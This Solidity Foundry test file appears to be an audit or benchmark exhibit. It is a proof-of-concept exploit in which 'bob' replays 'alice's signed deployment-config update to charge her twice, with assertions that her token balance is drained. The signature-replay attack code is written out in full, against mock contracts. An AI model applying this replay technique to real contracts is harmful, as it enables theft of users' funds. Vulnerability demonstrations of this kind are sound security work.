// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";
import "forge-std/Test.sol";

contract Exploit_112_L05_r1 is ExhibitHarness {
    address internal alice;
    address internal bob;
    address internal worker;
    bytes32 internal pid;
    bytes32 internal reqId;
    uint256 internal constant COST = 100e18;

    function exploit() internal override {
        alice = vm.addr(0xA11CE);
        bob = address(0xB0B);
        worker = workerAddress;
        pid = keccak256("replay-project");

        _victim(alice);
        _attacker(bob);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_victim_extra_approval", 1);

        _setup();
        _workerProof();
        _aliceUpdate();
        _workerProof();
        _bobReplay();

        assertEq(mockToken.balanceOf(alice), 0, "alice drained");
        assertEq(mockToken.balanceOf(blueprint.feeCollectionWalletAddress()), 2 * COST, "fee wallet 2x");
    }

    function _setup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), COST);
        mockToken.mint(alice, 2 * COST);
        vm.prank(alice);
        mockToken.approve(address(blueprint), 2 * COST);
        vm.prank(alice);
        reqId = blueprint.createAgentWithToken(pid, "proposal", worker, "serverURL", address(mockToken));
    }

    function _workerProof() private {
        vm.prank(worker);
        blueprint.submitProofOfDeployment(pid, reqId, "proof");
    }

    function _aliceUpdate() private {
        string memory cfg = "config1";
        bytes memory sig = _sign(cfg);
        vm.prank(alice);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), pid, reqId, cfg, sig);
    }

    function _bobReplay() private {
        string memory cfg = "config1";
        bytes memory sig = _sign(cfg);
        vm.prank(bob);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), pid, reqId, cfg, sig);
    }

    function _sign(string memory cfg) private returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, cfg, "app.crestal.network");
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xA11CE, digest);
        return abi.encodePacked(r, s, v);
    }
}
